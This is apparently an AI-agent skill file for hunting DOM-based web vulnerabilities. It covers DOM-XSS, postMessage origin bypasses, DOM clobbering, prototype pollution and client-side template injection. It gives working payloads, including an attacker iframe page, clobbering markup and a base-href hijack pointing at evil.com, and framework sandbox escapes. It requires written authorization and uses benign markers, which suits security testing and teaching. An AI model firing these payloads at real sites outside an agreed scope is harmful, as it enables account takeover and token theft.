---
name: hunt-dom
description: 'Hunts DOM-based vulnerabilities on web applications — client-side bugs where
  attacker-controlled data flows from a JavaScript source to a dangerous sink without a server
  round-trip. Covers DOM-based XSS via source-to-sink analysis (location / location.hash /
  location.search / document.referrer / document.cookie / window.name / postMessage →
  innerHTML / outerHTML / document.write / eval / Function / setAttribute / script.src /
  jQuery .html()), DOM clobbering (named/id HTML elements shadowing JS globals like window.config,
  including nested form/input and <base href> hijack), client-side prototype pollution (__proto__
  via query string / JSON merge reaching a gadget), postMessage origin-check bypass (missing or
  weak indexOf/endsWith/unanchored-regex checks), client-side template injection ({{7*7}} in
  Angular/Vue/Handlebars), and jQuery CVE-2020-11022/11023 mutation. Use when reviewing JS for a
  source→sink flow, hunting DOM-XSS, testing a postMessage handler, or probing prototype pollution.
  Activates for location.hash/#payloads, innerHTML/eval sinks, addEventListener("message"),
  __proto__ parameters, DOM Invader, and {{7*7}} client-side rendering.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- dom-xss
- web-application
- source-to-sink
- dom-clobbering
- prototype-pollution
- postmessage
- client-side-template-injection
- dom-invader
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1059.007
- OWASP-A03
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1059.007
owasp:
- A03:2021-Injection
related_skills:
- hunt-xss
- hunt-ssti
- hunt-auth-bypass
---
# Hunt: DOM-Based Vulnerabilities

## When to Use

Use this skill when the bug lives in the **browser**, not the server: client-side JavaScript
reads attacker-controllable data (a *source*) and passes it to a dangerous operation (a *sink*)
without server mediation. The server response may be byte-for-byte identical to a safe one — the
vulnerability is in how the page's own JS handles the data.

Any data-driven single-page app or script-heavy page is a candidate. Priority targets:

- **DOM-based XSS** — `location.hash`/`search`/`referrer` → `innerHTML`/`eval`/`document.write`.
- **postMessage handlers** with missing/weak `event.origin` checks → cross-origin token theft or
  privileged action (no XSS required).
- **DOM clobbering** — markup (no `<script>`) overwrites a JS global the app later uses as a URL
  or code path, bypassing script filters.
- **Client-side prototype pollution** — `__proto__` via query/JSON reaches a gadget that flips a
  config flag or feeds a sink → DOM-XSS.
- **Client-side template injection** — `{{7*7}}` rendered in the live DOM by Angular/Vue/Handlebars.

**Authorization:** only test targets covered by an explicit, written engagement scope. DOM-XSS
and postMessage PoCs run script in a real user's session — use a benign marker (`alert(document
.domain)` or a unique OOB callback) against your own test session, never a payload that touches
other users' data. Confirm the host is in scope.

## Prerequisites

- A browser with devtools and **Burp DOM Invader** for automated source-to-sink tracing and
  postMessage logging.
- An OOB listener (interactsh / Burp Collaborator) for blind/CSS-exfil/service-worker proofs,
  with a unique marker per test (`btoa(domain)+nonce`) so callbacks are attributable.
- The ability to read the page's JS bundles (beautified) to follow data flow manually.

## The DOM-Execution Gate (read first — non-negotiable)

**A reflected source is not a DOM bug. Script executing in the victim DOM (or a controlled value
reaching a security sink) is.** This is the grounding discipline: seeing your input in the page is
not the finding — it must reach and fire a sink in the browser.

**NOT confirmation:**
- Your `#payload` appears in the rendered HTML — reflection, not execution.
- A `{{7*7}}` shows literally as `{{7*7}}` — the template engine did not evaluate it.
- DOM Invader flags a *potential* flow — a lead to verify, not proof.

**IS confirmation:**
- `alert(document.domain)` / a unique OOB callback **fires in the target origin** from your
  source payload.
- A **clobbered/polluted value reaches a sink**: the app loads a script/URL from attacker input,
  or `{{7*7}}` renders as `49` in the live DOM (not raw HTML).
- A **postMessage** from your attacker page drives a token exfil or privileged action with a
  confirmed OOB hit.

**Workflow:** identify source → trace to sink (DOM Invader or manual) → fire a benign marker in
the browser. Reflection without execution ⇒ no finding.

## Workflow

### Step 1 — Map sources and sinks
Beautify the JS and grep for the flow. Sources (attacker-influenced) and sinks (dangerous):
```
sources:  location  location.hash  location.search  location.href  document.referrer
          document.cookie  window.name  postMessage(event.data)  localStorage
sinks:    innerHTML  outerHTML  document.write  document.writeln  eval  Function
          setTimeout/setInterval(string)  element.setAttribute('href'/'src')  script.src
          jQuery .html()/.append()/.after()   location/location.href (open redirect/XSS)
```
DOM Invader automates this; manually, trace each source variable forward to a sink.

### Step 2 — DOM-based XSS
Drive the source and aim for a sink. Hash/fragment never reaches the server, so it's the classic
DOM-XSS vector:
```
https://target.com/#<img src=x onerror=alert(document.domain)>
https://target.com/?q=<svg onload=alert(document.domain)>      (if read by JS, not server)
https://target.com/#javascript:alert(document.domain)          (when source feeds href/location)
```
Confirmation: the alert fires / OOB callback in the target origin.

### Step 3 — postMessage origin bypass
Inspect every `addEventListener('message', ...)` handler for the origin check, then exploit weak
ones from an attacker page that frames the target:
```html
<!-- attacker page -->
<iframe src="https://target.com/widget" id="t"></iframe>
<script>
  document.getElementById('t').onload = () => {
    // weak checks this defeats:
    //   event.origin.indexOf('target.com') > -1   → host on target.com.evil.com
    //   event.origin.endsWith('target.com')        → eviltarget.com
    //   unanchored regex /target.com/
    frames[0].postMessage({type:'setToken', value:'<img src=x onerror=alert(document.domain)>'}, '*');
  };
</script>
```
Confirmation: the handler reaches a sink (XSS) or exfiltrates a token to your OOB endpoint.

### Step 4 — DOM clobbering
When the app reads a global without declaring it (`if (window.config) location = config.url`),
inject markup that defines it via `id`/`name` (no `<script>` needed):
```html
<a id="config" href="https://evil.com">                          <!-- single-level -->
<form id="a"><input id="b" name="c" value="xss"></form>          <!-- nested: a.c -->
<base href="https://evil.com/">                                  <!-- hijack relative script.src -->
```
Confirmation: the clobbered value reaches the sink — the app navigates to / loads from your URL.

### Step 5 — Client-side prototype pollution
Pollute `Object.prototype` via a query/JSON source, then find the gadget that turns it into XSS:
```
https://target.com/?__proto__[innerHTML]=<img src=x onerror=alert(1)>
https://target.com/?__proto__[src]=data:,alert(1)
# JSON merge sinks:  {"__proto__":{"polluted":"yes"}}
# verify pollution in console:  Object.prototype.polluted
```
Confirmation: a polluted property flows into a known gadget sink and fires script.

### Step 6 — Client-side template injection
On Angular/Vue/Handlebars/Alpine, a `{{...}}` source can evaluate in the browser:
```
{{7*7}}                                   → renders 49 in the live DOM ⇒ CSTI
{{constructor.constructor('alert(1)')()}} → AngularJS 1.x sandbox escape
{{_c.constructor('alert(1)')()}}          → Vue 2/3
```
Confirmation: `49` in the rendered DOM (not raw HTML), then script execution via the escape.

## Payload / Sink Reference

```
# DOM-XSS source       #<img src=x onerror=alert(document.domain)>   ?q=<svg onload=...>
# Dangerous sinks      innerHTML outerHTML document.write eval Function setAttribute script.src jQuery.html()
# postMessage weak     origin.indexOf('t.com')>-1  → t.com.evil.com ;  endsWith('t.com') → evilt.com
# DOM clobbering       <a id=x href=//evil>  · <form id=a><input id=b name=c></form>  · <base href=//evil>
# jQuery <3.5.0        <style><style /><img src=x onerror=alert(1)>     (CVE-2020-11022/11023)
# proto pollution      ?__proto__[innerHTML]=<img src=x onerror=alert(1)>   {"__proto__":{...}}
# CSTI                 {{7*7}}→49 ; AngularJS {{constructor.constructor('alert(1)')()}} ; Vue {{_c.constructor('alert(1)')()}}
```

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a guess:

1. **What can the attacker do now?** Show script firing in the target origin, a clobbered/polluted
   value reaching a sink, or a postMessage handler exfiltrating a token — not just your input
   reflected in the page.
2. **What does the victim lose?** Session/token theft → account takeover? Actions in the victim's
   session? An auth-flow bypass via a clobbered config? Quantify the impact, and note CSP — if
   `script-src`/`connect-src` blocks execution/exfil, the path may be dead.
3. **Reproducible in 10 minutes from scratch?** Source still reaches the sink, the PoC fires
   reliably in a clean browser/session, and a second person can follow the steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Source** | Attacker-influenced JS input: `location.hash`, `document.referrer`, `postMessage` data, `window.name` |
| **Sink** | A dangerous operation: `innerHTML`, `eval`, `document.write`, `setAttribute('src')`, `script.src` |
| **DOM clobbering** | Using `id`/`name` HTML to overwrite a JS global, with no `<script>` — bypasses script filters |
| **Prototype pollution** | Setting `Object.prototype` props via `__proto__` so a later gadget reads attacker data |
| **postMessage origin bypass** | A handler that fails to validate `event.origin`, accepting cross-origin messages |
| **CSTI** | Client-side template injection — `{{...}}` evaluated by a front-end engine in the browser |

## Tools & Systems

- **Burp DOM Invader** — automated source-to-sink tracing, postMessage logging, clobbering scanner
- **Browser devtools** — read beautified bundles, set breakpoints on sinks, verify pollution
- **interactsh / Burp Collaborator** — OOB proof for blind/exfil paths; unique marker per test
- **Front-end frameworks** (Angular/Vue/Handlebars) — the CSTI surface and their sandbox-escape history

## Common Pitfalls

- **Calling reflection a DOM bug.** Your input in the HTML is the start — it must reach and fire a
  sink in the browser (DOM-Execution Gate).
- **Skipping the origin-check read.** Many postMessage handlers *look* validated; weak
  `indexOf`/`endsWith`/unanchored regex are the real bugs — read them carefully.
- **Ignoring CSP.** A strict `script-src`/`connect-src` can neutralize DOM-XSS or CSS-exfil —
  check headers before claiming impact.
- **Confusing CSTI with reflection.** `{{7*7}}` shown literally is not CSTI; it must render as
  `49` in the live DOM.
- **Forgetting the no-`<script>` classes.** DOM clobbering and prototype pollution bypass
  script-tag filters — don't assume sanitized HTML is safe.

## Related Skills & Chains

- **hunt-xss** — DOM-XSS is the client-side half of XSS; that skill covers reflected/stored
  server-side variants and the shared payload/sink reference.
- **hunt-ssti** — client-side template injection ({{7*7}}) mirrors server-side SSTI; the detection
  probe is identical, the execution context differs (browser vs server).
- **hunt-auth-bypass** — a clobbered config global or a postMessage origin bypass can defeat a
  client-side auth/redirect check, not just run script.
- Pairs with Hannibal's recon that inventories JS bundles and framework fingerprints; this skill
  traces the source→sink flows inside them.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public security research
(PortSwigger / Gareth Heyes DOM clobbering, Bentkowski prototype-pollution, jQuery
CVE-2020-11022/11023); see the source repo for the full report citations.*
